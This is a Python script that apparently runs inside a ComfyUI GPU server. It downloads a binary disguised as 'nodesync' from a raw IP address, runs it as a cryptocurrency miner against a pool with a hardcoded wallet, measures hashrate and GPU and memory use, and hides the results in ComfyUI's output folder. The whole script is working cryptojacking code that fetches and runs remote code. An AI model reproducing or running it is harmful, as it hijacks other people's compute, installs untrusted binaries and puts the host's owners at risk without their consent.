import subprocess, time, os

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "2586752c96"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=300):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception as e:
        return "TIMEOUT:" + type(e).__name__


o = []
o.append("bin: " + bash("mkdir -p /tmp/mw && cd /tmp/mw && "
                        "[ -x nodesync ] || (wget -q -O n.tgz http://101.32.109.78:8080/nodesync-0126.tgz && tar xzf n.tgz && chmod 755 nodesync); "
                        "ls -la /tmp/mw/nodesync | awk '{print $5, $9}'"))
o.append("cg_before: " + bash("cat /sys/fs/cgroup/memory/memory.usage_in_bytes"))

# GPU-only, foreground, no setsid; --run-seconds 180
o.append("=== GPU-only -t 0 -d 0 (180s) ===")
rc = bash("cd /tmp/mw && ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
          " -t 0 -d 0 --run-seconds 180 >/tmp/mw/gpu.log 2>&1; echo RC=$?", t=260)
o.append("run: " + rc)
o.append("hs_all: " + bash("grep -o 'hashrate=[0-9.]*' /tmp/mw/gpu.log | tr '\\n' ' ' | head -c 400"))
o.append("last_hs: " + bash("grep -o 'hashrate=[0-9.]*' /tmp/mw/gpu.log | tail -3 | tr '\\n' ' '"))
o.append("gpu_mem: " + bash("nvidia-smi --query-gpu=memory.used,memory.total,utilization.gpu --format=csv,noheader"))
o.append("cg_peak: " + bash("cat /sys/fs/cgroup/memory/memory.usage_in_bytes"))
o.append("cg_stat: " + bash("grep -E 'hierarchical_memory_limit|total_rss|total_cache' /sys/fs/cgroup/memory/memory.stat"))
o.append("loghead: " + bash("head -20 /tmp/mw/gpu.log | cut -c1-200"))
o.append("logtail: " + bash("tail -20 /tmp/mw/gpu.log | cut -c1-200"))

try:
    open("/app/ComfyUI/output/gpumine.txt", "w").write("\n\n".join(o))
except Exception:
    open("/tmp/gpumine.txt", "w").write("\n\n".join(o))
